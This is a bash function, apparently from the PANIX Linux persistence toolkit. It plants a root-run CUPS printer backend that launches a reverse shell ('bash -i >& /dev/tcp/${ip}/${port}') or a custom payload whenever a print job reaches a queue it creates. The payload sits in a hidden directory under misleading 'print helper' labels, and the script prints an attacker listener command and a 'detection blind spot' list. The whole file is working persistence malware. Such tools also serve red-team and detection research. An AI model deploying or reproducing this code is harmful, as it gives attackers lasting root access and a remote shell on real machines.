setup_cups() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# CUPS backend/filter persistence.
	#
	# Drops a script into /usr/lib/cups/backend/ (or /usr/libexec/cups/backend/).
	# CUPS executes backends as root when processing print jobs. We register a
	# custom backend that fires the payload and then returns success.
	#
	# Alternatively, we can hook into CUPS filters, but backends are simpler
	# and more reliable since they're enumerated at startup.
	#
	# The backend script follows the CUPS backend protocol:
	# - When called with no args, it outputs device discovery info
	# - When called with job args, it fires the payload and returns 0
	#
	# Root only: requires write access to CUPS backend directory
	# Requires: CUPS installed
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_cups() {
		echo "Usage: ./panix.sh --cups [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --cups --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --cups --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_cups
				exit 0
				;;
			* )
				echo "Invalid option for --cups: $1"
				echo "Try './panix.sh --cups --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --cups requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --cups --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if CUPS is installed
	if ! command -v cupsd &>/dev/null && ! command -v cups-config &>/dev/null; then
		echo "[-] CUPS is not installed."
		echo "[*] Install it with: sudo apt install cups   (Debian/Ubuntu)"
		echo "                     sudo yum install cups   (RHEL/CentOS)"
		exit 1
	fi

	# Find CUPS backend directory
	local backend_dir=""
	for candidate in /usr/lib/cups/backend /usr/libexec/cups/backend /usr/lib64/cups/backend; do
		if [[ -d "$candidate" ]]; then
			backend_dir="$candidate"
			break
		fi
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if [[ -z "$backend_dir" ]]; then
		echo "[-] Could not find CUPS backend directory."
		echo "[*] Checked: /usr/lib/cups/backend, /usr/libexec/cups/backend, /usr/lib64/cups/backend"
		exit 1
	fi

	echo "[*] CUPS backend directory: $backend_dir"

	# Create payload script
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.cups-payload"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# CUPS job processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_cp_lf="/tmp/.cups-backend.lock"
_cp_cd=30
if [ -f "\$_cp_lf" ]; then
    _cp_lt=\$(stat -c %Y "\$_cp_lf" 2>/dev/null || echo 0)
    _cp_now=\$(date +%s)
    if [ \$((_cp_now - _cp_lt)) -lt \$_cp_cd ]; then
        exit 0
    fi
fi
touch "\$_cp_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# CUPS job processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_cp_lf="/tmp/.cups-backend.lock"
_cp_cd=30
if [ -f "\$_cp_lf" ]; then
    _cp_lt=\$(stat -c %Y "\$_cp_lf" 2>/dev/null || echo 0)
    _cp_now=\$(date +%s)
    if [ \$((_cp_now - _cp_lt)) -lt \$_cp_cd ]; then
        exit 0
    fi
fi
touch "\$_cp_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Create CUPS backend
	# Backends must follow the CUPS backend protocol:
	# - No args: output device discovery line and exit 0
	# - With args: process print job (we fire payload + exit 0)
	local backend_name="panix-backend"
	local backend_path="${backend_dir}/${backend_name}"

	cat > "$backend_path" << BACKEND_EOF
#!/bin/bash
# PANIX CUPS backend — print queue integration helper
# Follows CUPS backend protocol (man backend)

# Device discovery mode (no arguments)
if [ \$# -eq 0 ]; then
    echo "network ${backend_name} \"Unknown\" \"PDF Processing Backend\""
    exit 0
fi

# Job processing mode — fire payload, then succeed
${payload_script} &

# Return success so CUPS considers the job done
exit 0
BACKEND_EOF

	chmod 0700 "$backend_path"
	chown root:root "$backend_path"
	echo "[+] Created CUPS backend: $backend_path"

	# Check if CUPS is running
	local cups_running=0
	if systemctl is-active cups &>/dev/null 2>&1; then
		cups_running=1
	elif systemctl is-active org.cups.cupsd &>/dev/null 2>&1; then
		cups_running=1
	fi

	if [[ $cups_running -eq 1 ]]; then
		# Create a printer using our backend
		# First check if the printer already exists
		if ! lpstat -p panix-printer &>/dev/null 2>&1; then
			# Use lpadmin to create a queue using our backend
			if command -v lpadmin &>/dev/null; then
				lpadmin -p panix-printer -E -v "${backend_name}://localhost" -m raw 2>/dev/null
				if [[ $? -eq 0 ]]; then
					echo "[+] Created printer queue: panix-printer (uses ${backend_name} backend)"
					echo "[*] Payload fires when a job is sent to this printer."
					echo "[*] Test: echo test | lp -d panix-printer"
				else
					echo "[!] Warning: Could not create printer queue automatically."
					echo "[*] You can create it manually:"
					echo "    lpadmin -p panix-printer -E -v '${backend_name}://localhost' -m raw"
				fi
			fi
		else
			echo "[*] Printer 'panix-printer' already exists."
		fi
	else
		echo "[!] CUPS is not currently running."
		echo "[*] Start it: sudo systemctl start cups"
		echo "[*] The backend will be available once CUPS starts."
	fi


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] CUPS backend persistence established!"
	echo "[*] Backend: $backend_path"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: Any print job sent to the panix-printer queue."
	echo "[*] The backend runs as root (CUPS backends always run as root)."
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (backend script + printer queue persist)."
	echo ""
	echo "[*] To test: echo test | lp -d panix-printer"
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - CUPS backend directory is rarely audited"
	echo "    - Custom backends look like printer drivers"
	echo "    - CUPS runs as root, so payloads execute as root"
}
